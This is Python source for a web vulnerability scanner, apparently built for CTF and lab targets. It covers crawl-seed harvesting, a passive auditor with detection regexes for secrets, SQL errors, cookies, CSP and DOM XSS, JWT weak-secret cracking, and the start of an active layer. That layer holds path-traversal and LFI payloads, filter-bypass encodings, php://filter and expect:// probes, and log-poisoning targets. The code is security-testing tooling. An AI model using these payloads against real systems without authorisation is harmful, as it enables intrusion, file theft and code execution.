        """Harvest crawl seeds from robots.txt (Disallow/Allow) and sitemap.xml (<loc>). These
        list hidden/unlinked paths — where a CTF hides its next stage/flag. Best-effort; a missing
        or HTML-404 robots.txt just yields nothing."""
        sp = _url.urlparse(seed)
        origin = f"{sp.scheme or 'http'}://{sp.netloc}"
        out: list[str] = []
        try:
            rr = await self.client.send(Request(method="GET", url=origin + "/robots.txt"))
            if rr.status == 200 and rr.text and "<html" not in rr.text[:200].lower():
                for line in rr.text.splitlines():
                    m = re.match(r"\s*(?:dis)?allow\s*:\s*(\S+)", line, re.I)
                    if m and m.group(1) not in ("/", "*", ""):
                        out.append(_url.urljoin(origin + "/", m.group(1).split("#")[0].replace("*", "")))
                    sm = re.match(r"\s*sitemap\s*:\s*(\S+)", line, re.I)
                    if sm:
                        out.append(sm.group(1).strip())
        except Exception:
            pass
        try:
            sr = await self.client.send(Request(method="GET", url=origin + "/sitemap.xml"))
            if sr.status == 200 and sr.text:
                # sitemap <loc> values are XML-escaped (& -> &amp;) and may be namespaced
                # (<image:loc>) — unescape so multi-param query URLs are fetched correctly.
                for loc in re.findall(r"<(?:\w+:)?loc>\s*([^<\s]+)\s*</(?:\w+:)?loc>", sr.text, re.I):
                    out.append(_htmlmod.unescape(loc))
        except Exception:
            pass
        # Well-known API specs (Swagger / OpenAPI) — list every endpoint in a `paths` map that is never
        # linked from a page. Parse them so modern API apps get their routes audited (brokencrystals,
        # Juice Shop, etc.). {id}-style path params are substituted with a sample value.
        for spec in ("/swagger.json", "/openapi.json", "/v2/api-docs", "/v3/api-docs",
                     "/api-docs", "/api/swagger.json", "/swagger/v1/swagger.json", "/api/openapi.json"):
            try:
                srp = await self.client.send(Request(method="GET", url=origin + spec))
                head = (srp.text or "")[:400].lower()
                if srp.status != 200 or not srp.text or not ('"paths"' in (srp.text or "")[:6000]
                                                             or "swagger" in head or "openapi" in head):
                    continue
                obj = json.loads(srp.text)
                if not isinstance(obj, dict):
                    continue
                base_path = obj.get("basePath", "") if isinstance(obj.get("basePath"), str) else ""
                paths = obj.get("paths", {})
                if isinstance(paths, dict):
                    for p in list(paths)[:50]:
                        concrete = re.sub(r'\{[^}]+\}', "1", str(p))
                        out.append(origin + base_path + concrete)
                break  # one spec is enough
            except Exception:
                continue
        seen, keep = set(), []
        for u in out:
            u = (u or "").strip().split("#")[0]
            if not u or u in seen:
                continue
            try:
                if self.same_host_only and _url.urlparse(u).netloc and _url.urlparse(u).netloc != sp.netloc:
                    continue
            except ValueError:
                # malformed robots/sitemap URL (unbalanced []) — skip, don't abort seed harvesting
                continue
            seen.add(u)
            keep.append(u)
            if len(keep) >= 40:
                break
        return keep


# ── passive auditor ─────────────────────────────────────────────────────────
# DBMS error signatures (a normal response leaking these is itself an info-disclosure /
# potential-SQLi finding — no payload sent).
_SQL_ERRORS = re.compile(
    # MySQL / MariaDB — incl. modern PHP 8 mysqli exceptions (mysqli throws by default since 8.1) and
    # MariaDB (the default MySQL fork on most Linux) whose error names the server 'MariaDB', not
    # 'MySQL' — the old `SQL syntax.*MySQL` missed both, so DVWA-class apps evaded error-based SQLi.
    r"SQL syntax.*(?:MySQL|MariaDB)|You have an error in your SQL syntax|mysqli_sql_exception|"
    r"check the manual that corresponds to your (?:MySQL|MariaDB)|Warning.*mysqli?|"
    r"MySQLSyntaxErrorException|valid MySQL result|"
    r"PostgreSQL.*ERROR|pg_query\(\)|PG::SyntaxError|"
    r"ORA-\d{5}|Oracle error|quoted string not properly terminated|"
    r"Microsoft OLE DB Provider|Unclosed quotation mark|Incorrect syntax near|"
    r"System\.Data\.SqlClient\.SqlException|SQLServer JDBC Driver|"
    r"SQLite/JDBCDriver|SQLite\.Exception|sqlite3\.OperationalError|"
    r"SQLSTATE\[", re.IGNORECASE)

_STACK_TRACES = re.compile(
    r"Traceback \(most recent call last\)|java\.lang\.[A-Za-z.]+Exception|"
    r"at [a-zA-Z0-9_.$]+\([A-Za-z0-9_]+\.java:\d+\)|"
    r"System\.Web\.HttpException|Microsoft \.NET Framework|"
    r"Fatal error:.*on line \d+|Notice:.*on line \d+|"
    r"Whitespace at the beginning|Undefined index:", re.IGNORECASE)

_SECRETS = re.compile(
    r"-----BEGIN (?:RSA|EC|OPENSSH|PGP) PRIVATE KEY-----|"
    r"AKIA[0-9A-Z]{16}|"                                   # AWS access key id
    r"AIza[0-9A-Za-z_\-]{35}|"                             # Google API key
    r"sk-[A-Za-z0-9]{20,}|"                                # generic secret key
    r"xox[baprs]-[0-9A-Za-z\-]{10,}|"                      # Slack token
    r"ghp_[0-9A-Za-z]{36}", re.IGNORECASE)

_PRIVATE_IP = re.compile(r"\b(?:10\.\d{1,3}|192\.168|172\.(?:1[6-9]|2\d|3[01]))\.\d{1,3}\.\d{1,3}\b")
_EMAIL = re.compile(r"[a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,}")
# serialized objects (Java/PHP/.NET ViewState/pickle) — insecure-deserialization surface
_SERIALIZED = re.compile(r"rO0AB[A-Za-z0-9+/]|aced0005|\bO:\d+:\"|__reduce__|/wEPD[A-Za-z0-9+/]{20,}")
_SOURCE_DISC = re.compile(r"<\?php[\s=]|<%@\s*Page|<%@\s*Import|#!/usr/bin/(?:perl|python|ruby)|"
                          r"require\s*\(\s*['\"]\./|import\s+java\.|package\s+[a-z]+;", re.IGNORECASE)
_DIR_LISTING = re.compile(r"<title>\s*Index of /|Directory Listing For|\[To Parent Directory\]|"
                          r"<h1>Index of /", re.IGNORECASE)
_SSN = re.compile(r"\b\d{3}-\d{2}-\d{4}\b")
_CC = re.compile(r"\b(?:4[0-9]{12}(?:[0-9]{3})?|5[1-5][0-9]{14}|3[47][0-9]{13}|6(?:011|5[0-9]{2})[0-9]{12})\b")
_DB_CONNSTR = re.compile(r"(?:Data Source|Server|Initial Catalog|User ID|Password)\s*=\s*[^;'\"]+;"
                         r"|mongodb(?:\+srv)?://|postgres(?:ql)?://[^\s]+:[^\s]+@|mysql://[^\s]+:[^\s]+@", re.IGNORECASE)
_SESSION_URL = re.compile(r"[?&](?:jsessionid|phpsessid|asp\.?net_?sessionid|sid|session|token|auth)="
                          r"[A-Za-z0-9%_\-]{8,}", re.IGNORECASE)
_PASS_PARAM = re.compile(r"[?&](?:pass|passwd|password|pwd)=[^&\s]+", re.IGNORECASE)
_DOM_SOURCES = re.compile(
    r"location\.(?:search|hash|href)|document\.(?:URL|referrer)|"
    r"URLSearchParams\s*\(|\b(?:new\s+)?URL\s*\(\s*(?:location|window\.location)\b|"
    r"window\.name", re.IGNORECASE)
_DOM_SINKS = re.compile(
    r"\.innerHTML\s*=|\.outerHTML\s*=|insertAdjacentHTML\s*\(|document\.write(?:ln)?\s*\(|"
    r"\beval\s*\(|dangerouslySetInnerHTML|(?:src|href)\s*=\s*location", re.IGNORECASE)
_SOURCE_MAP = re.compile(r"sourceMappingURL\s*=\s*([^\s*]+)", re.IGNORECASE)
_CROSS_ORIGIN_SCRIPT = re.compile(
    r"<script\b[^>]*\bsrc\s*=\s*[\"'](https?://[^\"']+)[\"'][^>]*>", re.IGNORECASE)


def _luhn_ok(num: str) -> bool:
    digits = [int(c) for c in num if c.isdigit()]
    if len(digits) < 13:
        return False
    s, alt = 0, False
    for d in reversed(digits):
        if alt:
            d *= 2
            if d > 9:
                d -= 9
        s += d
        alt = not alt
    return s % 10 == 0

SECURITY_HEADERS = {
    "content-security-policy": "Missing Content-Security-Policy",
    "x-content-type-options": "Missing X-Content-Type-Options (MIME sniffing)",
    "x-frame-options": "Missing X-Frame-Options / frame-ancestors (clickjacking)",
}
# lower-priority headers Burp flags when absent on an HTML document.
_EXTRA_HEADERS = {
    "referrer-policy": "Missing Referrer-Policy (full URL leaks in the Referer header)",
    "permissions-policy": "Missing Permissions-Policy (no feature-policy restrictions)",
}


def _ver_tuple(v: str) -> tuple:
    nums = re.findall(r"\d+", v)[:4]
    return tuple(int(p) for p in nums) if nums else (0,)


# retire.js-style client-side library CVE table — flag a detected version BELOW the safe version.
# name -> (compiled regex capturing the semver, safe_version_tuple, note). Ordered so jQuery-UI is
# matched before the broader jQuery pattern.
# NOTE: the gap class excludes " ' < > so a match cannot cross a quote / tag / attribute boundary
# into a DIFFERENT library's version (that over-match reported current libs as outdated = FP).
_JS_VULN = [
    ("jQuery UI",  re.compile(r"jquery[.\-]*ui[^\d\n\"'<>]{0,15}(\d+\.\d+\.\d+)", re.I),      (1, 13, 2), "XSS in datepicker/dialog widgets"),
    ("jQuery",     re.compile(r"jquery(?![.\-\s]*ui)[^\d\n\"'<>]{0,15}(\d+\.\d+\.\d+)", re.I), (3, 5, 0),  "XSS CVE-2020-11022/11023 (and older)"),
    ("AngularJS",  re.compile(r"angular(?:js)?[^\d\n\"'<>]{0,15}(1\.\d+\.\d+)", re.I),         (1, 8, 3),  "sandbox escape / prototype XSS"),
    ("Bootstrap",  re.compile(r"bootstrap[^\d\n\"'<>]{0,15}(\d+\.\d+\.\d+)", re.I),            (4, 3, 1),  "XSS via data-* CVE-2019-8331 (and 3.x)"),
    ("Lodash",     re.compile(r"lodash[^\d\n\"'<>]{0,15}(\d+\.\d+\.\d+)", re.I),               (4, 17, 21), "prototype pollution CVE-2021-23337"),
    ("Handlebars", re.compile(r"handlebars[^\d\n\"'<>]{0,15}(\d+\.\d+\.\d+)", re.I),           (4, 7, 7),  "prototype pollution / RCE CVE-2019-19919"),
    ("Moment.js",  re.compile(r"moment(?:[.\-]with[.\-]locales)?[^\d\n\"'<>]{0,15}(\d+\.\d+\.\d+)", re.I), (2, 29, 4), "ReDoS / path traversal CVE-2022-24785"),
    ("DOMPurify",  re.compile(r"purify[^\d\n\"'<>]{0,15}(\d+\.\d+\.\d+)", re.I),               (2, 4, 0),  "mutation-XSS bypass"),
]

# JWT detection + offline weakness analysis (deterministic — no auth context needed).
_JWT_RE = re.compile(r"eyJ[A-Za-z0-9_\-]{8,}\.eyJ[A-Za-z0-9_\-]{6,}\.[A-Za-z0-9_\-]*")
# small but realistic weak-secret wordlist for the HS256/384/512 crack (jwt_tool defaults + classics).
_JWT_SECRETS = ["secret", "password", "123456", "jwt", "key", "changeme", "admin", "test", "qwerty",
                "your-256-bit-secret", "your_jwt_secret", "secretkey", "supersecret", "s3cr3t",
                "jwtsecret", "private", "0000", "root", "default", "hmac", "token", "signature"]
_HS_ALGS = {"HS256": _hashlib.sha256, "HS384": _hashlib.sha384, "HS512": _hashlib.sha512}


def _b64url_json(seg: str):
    try:
        return json.loads(_b64.urlsafe_b64decode(seg + "=" * (-len(seg) % 4)))
    except Exception:
        return None


def _crack_jwt_secret(signing_input: str, sig_b64: str, alg: str):
    h = _HS_ALGS.get((alg or "").upper())
    if not h:
        return None
    for secret in _JWT_SECRETS:
        mac = _hmac.new(secret.encode(), signing_input.encode(), h).digest()
        if _b64.urlsafe_b64encode(mac).rstrip(b"=").decode() == sig_b64:
            return secret
    return None


class PassiveAuditor:
    """Analyse a response WITHOUT sending payloads — the free findings Burp's passive scanner
    catches: DB errors already present, stack traces, secrets, info disclosure, header/cookie
    hygiene, CORS misconfig. Returns WebFinding objects with concrete evidence."""

    def analyze(self, req: Request, resp: Response) -> list[WebFinding]:
        out: list[WebFinding] = []
        body = resp.text or ""
        low_headers = {k.lower(): v for k, v in (resp.headers or {}).items()}

        def add(cat, sev, evi, tech="passive", conf=0.7, verified=False, param=""):
            out.append(WebFinding(cat, sev, resp.url or req.url, param, evi, tech, conf, verified))

        m = _SQL_ERRORS.search(body)
        if m:
            add("sqli", "high", f"SQL error string present in the response: '{m.group(0)[:80]}' "
                "— the endpoint leaks DB errors; likely SQL-injectable.", "passive-error", 0.6)
        m = _STACK_TRACES.search(body)
        if m:
            add("info_disclosure", "medium", f"Stack trace / verbose error leaked: '{m.group(0)[:80]}'.",
                "passive", 0.7)
        m = _SECRETS.search(body)
        if m:
            add("secret_exposure", "high", f"Secret-looking token in the response: '{m.group(0)[:20]}...'.",
                "passive", 0.7)
        # info disclosure — only flag private IPs / emails that appear in a small response
        # or in headers (avoid noise on huge pages of user content)
        loc = low_headers.get("location", "")
        if _PRIVATE_IP.search(loc):
            add("info_disclosure", "low", f"Internal IP disclosed in Location header: {loc[:80]}", "passive", 0.8)
        # server / tech banner
        server = low_headers.get("server", "")
        powered = low_headers.get("x-powered-by", "") or low_headers.get("x-aspnet-version", "")
        if server or powered:
            add("info_disclosure", "info", f"Tech/version banner: server='{server}' powered='{powered}'.",
                "passive", 0.9)
        # security headers (only meaningful on an HTML document)
        ctype = low_headers.get("content-type", "")
        if "html" in ctype:
            for h, msg in SECURITY_HEADERS.items():
                if h not in low_headers:
                    add("headers", "low", msg, "passive", 0.9)
        # cookie hygiene
        setck = low_headers.get("set-cookie", "")
        if setck:
            flags = setck.lower()
            if "httponly" not in flags:
                add("headers", "low", f"Set-Cookie without HttpOnly: {setck[:80]}", "passive", 0.85)
            if "secure" not in flags and (resp.url or "").startswith("https"):
                add("headers", "low", f"Set-Cookie without Secure over HTTPS: {setck[:80]}", "passive", 0.85)
        # CORS misconfig — reflected origin with credentials
        acao = low_headers.get("access-control-allow-origin", "")
        acac = low_headers.get("access-control-allow-credentials", "")
        if acao == "*" and acac.lower() == "true":
            add("cors", "medium", "ACAO:* together with Allow-Credentials:true (invalid+risky config).",
                "passive", 0.8)
        elif acao.lower() == "null" and acac.lower() == "true":
            add("cors", "high", "CORS trusts the null origin together with credentials; "
                "sandboxed or opaque-origin contexts may read authenticated responses.",
                "passive", 0.9)
        elif acao and acao not in ("*", "null") and acac.lower() == "true":
            add("cors", "high", f"CORS trusts a specific origin with credentials (ACAO={acao[:60]}); "
                "if this reflects the request Origin it is exploitable.", "passive", 0.6)
            if "origin" not in {v.strip().lower() for v in low_headers.get("vary", "").split(",")}:
                add("cors", "medium", "Credentialed CORS response has a specific Allow-Origin but lacks "
                    "Vary: Origin; a shared cache may reuse one origin's policy for another.",
                    "cors-cache-vary", 0.75)
        if low_headers.get("access-control-allow-private-network", "").lower() == "true":
            add("cors", "medium", "Access-Control-Allow-Private-Network:true permits private-network "
                "access when the browser accepts the corresponding preflight policy.",
                "passive", 0.65)

        url = resp.url or req.url
        is_https = url.startswith("https")
        host = _url.urlparse(url).netloc

        # --- serialized objects / deserialization surface ---
        if _SERIALIZED.search(body):
            add("deserialization", "high", "Serialized object (Java/PHP/.NET ViewState/pickle) in the "
                "response — insecure-deserialization surface; test the sink.", "passive", 0.5)
        if "__viewstate" in body.lower():
            add("info_disclosure", "info", "ASP.NET __VIEWSTATE present — verify MAC/encryption "
                "(deserialization_test) before trusting it.", "passive", 0.6)
        # --- disclosures ---
        m = _DB_CONNSTR.search(body)
        if m:
            add("info_disclosure", "medium", f"Database connection string disclosed: '{m.group(0)[:60]}...'.",
                "passive", 0.7)
        if _SOURCE_DISC.search(body) and "text/html" not in ctype:
            add("info_disclosure", "low", "Server-side source code appears to be disclosed (raw script tags).",
                "passive", 0.55)
        if _DIR_LISTING.search(body):
            add("info_disclosure", "info", "Directory listing is enabled.", "passive", 0.85)
        emails = set(_EMAIL.findall(body))
        if len(emails) >= 3:
            add("info_disclosure", "info", f"{len(emails)} email addresses disclosed (e.g. {list(emails)[0]}).",
                "passive", 0.7)
        if _SSN.search(body):
            add("info_disclosure", "medium", "US SSN-format value disclosed in the response.", "passive", 0.5)
        for cc in _CC.findall(body):
            if _luhn_ok(cc):
                add("info_disclosure", "medium", f"Luhn-valid card number disclosed (…{cc[-4:]}).", "passive", 0.6)
                break
        if _PRIVATE_IP.search(body) and len(body) < 40000:
            add("info_disclosure", "info", "Internal/private IP disclosed in the response body.", "passive", 0.6)
        # --- URL / path artefacts ---
        path = _url.urlparse(url).path.lower()
        if path.endswith("/robots.txt") and resp.status == 200:
            add("info_disclosure", "info", "robots.txt is present (may reveal hidden paths).", "passive", 0.9)
        if re.search(r"(swagger|openapi)[-.]?(?:json|yaml|ui)|\"swagger\"\s*:|\"openapi\"\s*:", body[:4000], re.I) \
                or "swagger" in path or "openapi" in path:
            add("info_disclosure", "info", "OpenAPI/Swagger definition found — enumerates the API surface.", "passive", 0.7)
        if "graphql" in path or "__schema" in body or "\"data\":{\"__typename\"" in body:
            add("graphql", "low", "GraphQL endpoint detected — test introspection / field suggestions.", "passive", 0.6)
        # --- password / session hygiene ---
        if re.search(r'type=["\']?password', body, re.I) and not is_https:
            add("auth", "high", "Password field submitted over cleartext HTTP (no TLS).", "passive", 0.8)
        if _PASS_PARAM.search(url):
            add("auth", "low", "Password submitted in the URL query string.", "passive", 0.8, param="password")
        if _SESSION_URL.search(url):
            add("session", "medium", "Session token / auth value carried in the URL (leaks via logs/Referer).",
                "passive", 0.7)
        # --- more cookie hygiene ---
        if setck:
            fl = setck.lower()
            if "samesite" not in fl:
                add("headers", "low", "Set-Cookie without SameSite (CSRF surface).", "passive", 0.8)
            md = re.search(r"domain=\.([a-z0-9.\-]+)", fl)
            if md:
                add("headers", "low", f"Cookie scoped to a parent domain (.{md.group(1)}).", "passive", 0.7)
            if re.search(r"(pass|pwd|secret)=", fl):
                add("session", "medium", "A password/secret-looking value is set in a cookie.", "passive", 0.6)
            cookie_names = [part.strip().split("=", 1)[0] for part in re.split(r"\n|,(?=\s*[^;,\s=]+=[^;,]*)", setck)]
            for cookie_name in cookie_names:
                if cookie_name.startswith("__Host-") and (
                        not (re.search(r"(?:^|;)\s*secure(?:;|$)", fl)
                             and re.search(r"(?:^|;)\s*path=/\s*(?:;|$)", fl))
                        or re.search(r"\bdomain=", fl)):
                    add("headers", "medium", "__Host- cookie prefix is ineffective without "
                        "Secure, Path=/, and no Domain attribute.", "cookie-prefix", 0.85)
                elif cookie_name.startswith("__Secure-") and not re.search(r"\bsecure\b", fl):
                    add("headers", "medium", "__Secure- cookie prefix is used without Secure.",
                        "cookie-prefix", 0.85)
        # --- transport / content ---
        if is_https and "strict-transport-security" not in low_headers:
            add("headers", "low", "HSTS not enforced on an HTTPS response.", "passive", 0.85)
        elif is_https:
            hsts = low_headers.get("strict-transport-security", "")
            max_age = re.search(r"max-age\s*=\s*(\d+)", hsts, re.I)
            if not max_age or int(max_age.group(1)) < 15552000:
                add("headers", "low", "HSTS max-age is missing or shorter than 180 days.",
                    "passive", 0.75)
        if is_https and re.search(r'(?:src|href)=["\']http://', body):
            add("info_disclosure", "info", "Mixed content: an HTTPS page loads resources over HTTP.", "passive", 0.7)
        if "html" in ctype and not re.search(r'charset=', ctype) and not re.search(r'<meta[^>]+charset', body[:2000], re.I):
            add("info_disclosure", "info", "HTML response does not specify a charset.", "passive", 0.7)
        if is_https:
            cc_h = low_headers.get("cache-control", "").lower()
            if cc_h and "no-store" not in cc_h and ("public" in cc_h or "max-age" in cc_h):
                add("info_disclosure", "info", "Cacheable HTTPS response (may cache sensitive content).", "passive", 0.6)
        for m2 in re.finditer(r'<script[^>]+src=["\']https?://([a-z0-9.\-]+)', body, re.I):
            if m2.group(1) != host and "cdn" not in m2.group(1):
                add("info_disclosure", "info", f"Cross-domain script include from {m2.group(1)} (supply-chain).",
                    "passive", 0.6)
                break
        for script_match in _CROSS_ORIGIN_SCRIPT.finditer(body):
            tag = script_match.group(0)
            source_host = _url.urlsplit(script_match.group(1)).hostname or ""
            target_host = _url.urlsplit(url).hostname or ""
            if source_host and source_host != target_host and "integrity=" not in tag.lower():
                add("subresource_integrity", "medium",
                    f"Cross-origin script {script_match.group(1)[:100]!r} has no SRI integrity attribute; "
                    "a CDN compromise can alter executable client code.", "passive", 0.8)
                break
        source_map = _SOURCE_MAP.search(body)
        if source_map:
            add("info_disclosure", "medium",
                f"JavaScript source map reference disclosed ({source_map.group(1)[:100]}). "
                "Original source and internal paths may be recoverable.", "source-map", 0.85)
        # --- extra security headers (HTML docs) ---
        if "html" in ctype:
            for h, msg in _EXTRA_HEADERS.items():
                if h not in low_headers:
                    add("headers", "info", msg, "passive", 0.7)
        # --- CSP CONTENT analysis (when a policy IS present) — weak directives blunt XSS defence ---
        csp = low_headers.get("content-security-policy", "")
        if not csp and "html" in ctype:
            mcsp = re.search(r'<meta[^>]+http-equiv=["\']content-security-policy["\'][^>]*'
                             r'content=["\']([^"\']+)', body, re.I)
            csp = mcsp.group(1) if mcsp else ""
        if csp:
            cl = csp.lower()
            weak = []
            if "unsafe-inline" in cl and ("script-src" in cl or "default-src" in cl):
                weak.append("script-src allows 'unsafe-inline'")
            if "unsafe-eval" in cl:
                weak.append("'unsafe-eval' permitted")
            if re.search(r"(?:script-src|default-src)[^;]*(?:\s|:)\*(?![\w.-])", cl):
                weak.append("wildcard * in script/default-src")
            if "object-src" not in cl and "default-src" not in cl:
                weak.append("no object-src/default-src fallback")
            if re.search(r"script-src[^;]*\bhttp:", cl):
                weak.append("script-src allows cleartext http:")
            if weak:
                sev = "medium" if any(("unsafe-inline" in w or "wildcard" in w) for w in weak) else "low"
                add("csp", sev, "Weak Content-Security-Policy: " + "; ".join(weak)
                    + " — reduces XSS mitigation.", "passive", 0.7)
        # --- insecure / lax forms (HTML docs) ---
        if "html" in ctype:
            for fm in re.finditer(r'<form\b[^>]*>', body, re.I):
                am = re.search(r'action\s*=\s*["\']?([^"\'\s>]+)', fm.group(0), re.I)
                action = am.group(1) if am else ""
                if is_https and action.startswith("http://"):
                    add("insecure_form", "medium", f"Form submits over cleartext HTTP from an HTTPS page "
                        f"(action={action[:80]}) — credentials/data exposed in transit.", "passive", 0.8)
                elif action.startswith("http"):
                    ahost = _url.urlparse(action).netloc
                    if ahost and ahost != host:
                        add("insecure_form", "low", f"Form posts to a different host ({ahost}) — verify it is "
                            "trusted (data exfiltration surface).", "passive", 0.5)
            pw = re.search(r'<input\b[^>]*type=["\']?password[^>]*>', body, re.I)
            if pw and not re.search(r'autocomplete\s*=\s*["\']?(?:off|new-password)', pw.group(0), re.I):
                add("auth", "low", "Password field without autocomplete=off/new-password (browser may cache it).",
                    "passive", 0.5)
        # --- vulnerable client-side libraries (retire.js-style) ---
        for name, rx, safe, note in _JS_VULN:
            m = rx.search(body)
            if m:
                ver = _ver_tuple(m.group(1))
                if ver and ver < safe:
                    add("vulnerable_library", "medium", f"Outdated {name} {m.group(1)} (< "
                        f"{'.'.join(map(str, safe))}): {note}.", "passive", 0.6)
        # --- static DOM source-to-sink XSS surfaces (heuristic, never verified by response alone) ---
        scripts = re.findall(r"<script\b[^>]*>(.*?)</script\s*>", body, re.I | re.S)
        script_text = "\n".join(scripts) if scripts else body
        for source in _DOM_SOURCES.finditer(script_text):
            source_window = script_text[max(0, source.start() - 750):source.end() + 1500]
            sink = _DOM_SINKS.search(source_window)
            if sink:
                add("dom_xss", "medium",
                    "Potential DOM XSS data-flow: attacker-controlled browser state "
                    f"({source.group(0)[:50]!r}) appears near a dangerous sink "
                    f"({sink.group(0)[:50]!r}); runtime sanitization and execution were not verified.",
                    "static-dom-flow", 0.65, verified=False)
                break
        auth_material = bool(
            next((value for key, value in (req.headers or {}).items()
                  if key.lower() in {"authorization", "cookie"}), "")
        )
        sensitive_body = bool(re.search(r"\b(?:dashboard|account balance|private|profile)\b",
                                        body[:20000], re.I))
        cache_control = low_headers.get("cache-control", "").lower()
        if auth_material and sensitive_body and not (
                "no-store" in cache_control or "private" in cache_control):
            add("cache_control", "medium",
                "Authenticated sensitive response lacks Cache-Control: private or no-store; "
                "shared browser or intermediary caching may expose user data.",
                "passive", 0.75)
        # --- JWT weakness analysis (Set-Cookie + body) — decode, crack weak HS secret, flag none/exp ---
        seen_jwt: set = set()
        for jm in _JWT_RE.finditer((low_headers.get("set-cookie", "") or "") + "\n" + body):
            tok = jm.group(0)
            if tok in seen_jwt:
                continue
            seen_jwt.add(tok)
            parts = tok.split(".")
            if len(parts) != 3:
                continue
            hdr = _b64url_json(parts[0])
            if not isinstance(hdr, dict) or "alg" not in hdr:
                continue
            alg = str(hdr.get("alg", ""))
            payload = _b64url_json(parts[1])
            payload = payload if isinstance(payload, dict) else {}
            if alg.lower() == "none":
                add("jwt", "high", "JWT uses alg:none (unsigned) — forge arbitrary claims / auth bypass.",
                    "passive", 0.8, verified=True)
            elif alg.upper() in _HS_ALGS:
                secret = _crack_jwt_secret(parts[0] + "." + parts[1], parts[2], alg)
                if secret:
                    add("jwt", "critical", f"JWT signed with a weak/known {alg} secret '{secret}' — "
                        "forge any token (full authentication bypass).", "secret-crack", 0.95, verified=True)
            elif alg.upper().startswith(("RS", "ES", "PS")):
                add("jwt", "info", f"JWT uses asymmetric {alg}; test alg-confusion (RS256->HS256) and "
                    "kid / jku / x5u header injection.", "passive", 0.5)
            if "exp" not in payload:
                add("jwt", "low", f"JWT ({alg}) has no exp claim — the token never expires.", "passive", 0.6)
        return out


# ── active auditor (Layer 2) ────────────────────────────────────────────────
def _volatile_stripped_len(text: str) -> int:
    """Response 'signature size' with volatile bits removed (whitespace, digits, long hex
    tokens like CSRF/session values) so a boolean-diff isn't fooled by timestamps/tokens."""
    return len(re.sub(r"\s+|\d+|[A-Fa-f0-9]{16,}", "", text or ""))


def _close(a: int, b: int, tol: float = 0.02, floor: int = 24) -> bool:
    return abs(a - b) <= max(floor, tol * max(a, b, 1))


def _value_score(v: str) -> int:
    """Rank a candidate original value for testability: a real numeric id gives the cleanest
    boolean/quote differential; '0' and empty values often hit an empty/invalid record."""
    v = (v or "").strip()
    if not v:
        return 0
    if v == "0":
        return 1
    if v.isdigit():
        return 3
    return 2


# LFI file-content signatures (Linux + Windows) — proof the file was actually read.
_LFI_PROBES = [
    ("../../../../../../../../etc/passwd", re.compile(r"root:.*?:0:0:", re.S)),
    ("....//....//....//....//....//etc/passwd", re.compile(r"root:.*?:0:0:", re.S)),
    ("..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd", re.compile(r"root:.*?:0:0:", re.S)),
    (r"..\..\..\..\..\..\windows\win.ini", re.compile(r"\[extensions\]|\[fonts\]|16-bit app support", re.I)),
    ("php://filter/convert.base64-encode/resource=index", re.compile(r"[A-Za-z0-9+/]{80,}={0,2}")),
]

# ── LFI / path-traversal — maximally comprehensive payload matrices & oracles ──
# Every oracle below is EVIDENCE-based (a real file signature, a base64-decoded secret, an executed
# command's output, or a computed value the literal payload never contains) and is confirmed only
# when NEW vs the base page — a tutorial/CTF page that already shows /etc/passwd must never FP.
_LFI_PASSWD_RE   = re.compile(r"root:.*?:0:0:.*?:/", re.S)          # /etc/passwd 1st field
_LFI_WIN_INI_RE  = re.compile(r"\[extensions\]|\[fonts\]|\[mci extensions\]|16-bit app support", re.I)
_LFI_BOOT_INI_RE = re.compile(r"\[boot loader\]|\[operating systems\]|multi\(0\)disk\(0\)", re.I)
# /proc/self/environ — CGI/FastCGI env dump (several of these keys together only exist in a real env)
_LFI_ENVIRON_RE  = re.compile(r"(?:DOCUMENT_ROOT|SCRIPT_FILENAME|GATEWAY_INTERFACE|SERVER_SOFTWARE|"
                              r"SERVER_SIGNATURE|PATH_INFO|REQUEST_URI|HTTP_HOST)=")
# /proc/self/cmdline — NUL-separated argv of the web process
_LFI_CMDLINE_RE  = re.compile(r"(?:/usr/sbin/apache2|/usr/sbin/httpd|php-fpm|master process|nginx|"
                              r"/usr/bin/python|gunicorn|/usr/local/bin/php)")
_LFI_EXPECT_RE   = re.compile(r"uid=\d+\([^)]+\)\s*gid=\d+\(")     # expect:// RCE — `id` output
_LFI_PHP_SRC_RE  = re.compile(r"<\?php|<\?=")                       # php://filter source disclosure
# Apache/nginx combined-log line — proof a server log file was actually read
_LFI_ACCESSLOG_RE = re.compile(r'"(?:GET|POST|HEAD|PUT|OPTIONS|DELETE)\s+\S+\s+HTTP/\d(?:\.\d)?"\s+\d{3}')

# Deep sweeps absorb harmlessly at the filesystem root (extra ../ past / are ignored), so a short
# depth list already covers most nesting; a couple of shallow depths catch normalizers that collapse.
_LFI_DEPTHS = (8, 6, 4, 2)

# traversal separators. pre_encoded variants MUST be spliced RAW into the query (_raw_query_req),
# else InsertionPoint.mutate re-encodes the %xx and defeats the url/double-url/overlong evasion.
#            label            up-token    one-slash  pre_encoded
_LFI_NIX_SEPS = [
    ("plain",         "../",        "/",      False),
    ("nested-bypass", "....//",     "/",      False),   # strips a single ../ filter -> ../
    ("url",           "..%2f",      "%2f",    True),
    ("url-dotslash",  "%2e%2e%2f",  "%2f",    True),
    ("double-url",    "..%252f",    "%252f",  True),     # decoded once by WAF, once by app
    ("overlong-utf8", "..%c0%af",   "%c0%af", True),     # overlong UTF-8 encoding of '/'
]
_LFI_WIN_SEPS = [
    ("win-backslash", "..\\",       "\\",     False),
    ("win-url-bslash","..%5c",      "%5c",    True),
    ("win-fwdslash",  "../",        "/",      False),    # Windows accepts '/' too
]

# data:// & php://input RCE oracle — a product the literal payload never contains (product computed
# at import so there is no hand-arithmetic error), and absent from the base page.
_LFI_RCE_A, _LFI_RCE_B = 7919, 6553
_LFI_RCE_PROD = str(_LFI_RCE_A * _LFI_RCE_B)
_LFI_RCE_PHP  = f"<?php echo {_LFI_RCE_A}*{_LFI_RCE_B}; ?>"

# server log files worth reading (disclosure) and then poisoning (RCE via a PHP User-Agent)
_LFI_LOG_PATHS = (
    "var/log/apache2/access.log", "var/log/apache2/error.log", "var/log/apache/access.log",
    "var/log/nginx/access.log", "var/log/nginx/error.log", "var/log/httpd/access_log",
    "var/log/httpd/error_log", "var/log/httpd/access.log", "proc/self/fd/10", "proc/self/fd/11",
)


def _lfi_b64_find(body: str, needle: "re.Pattern") -> str:
    """Scan a response for base64 runs, decode each, and return the first decoded text that matches
    `needle` (e.g. passwd contents or `<?php`). This is the php://filter oracle: the base64 blob is
    NOT the literal payload and the decoded secret is absent from base -> reflection-proof."""
    for m in re.finditer(r"[A-Za-z0-9+/]{24,}={0,2}", body or ""):
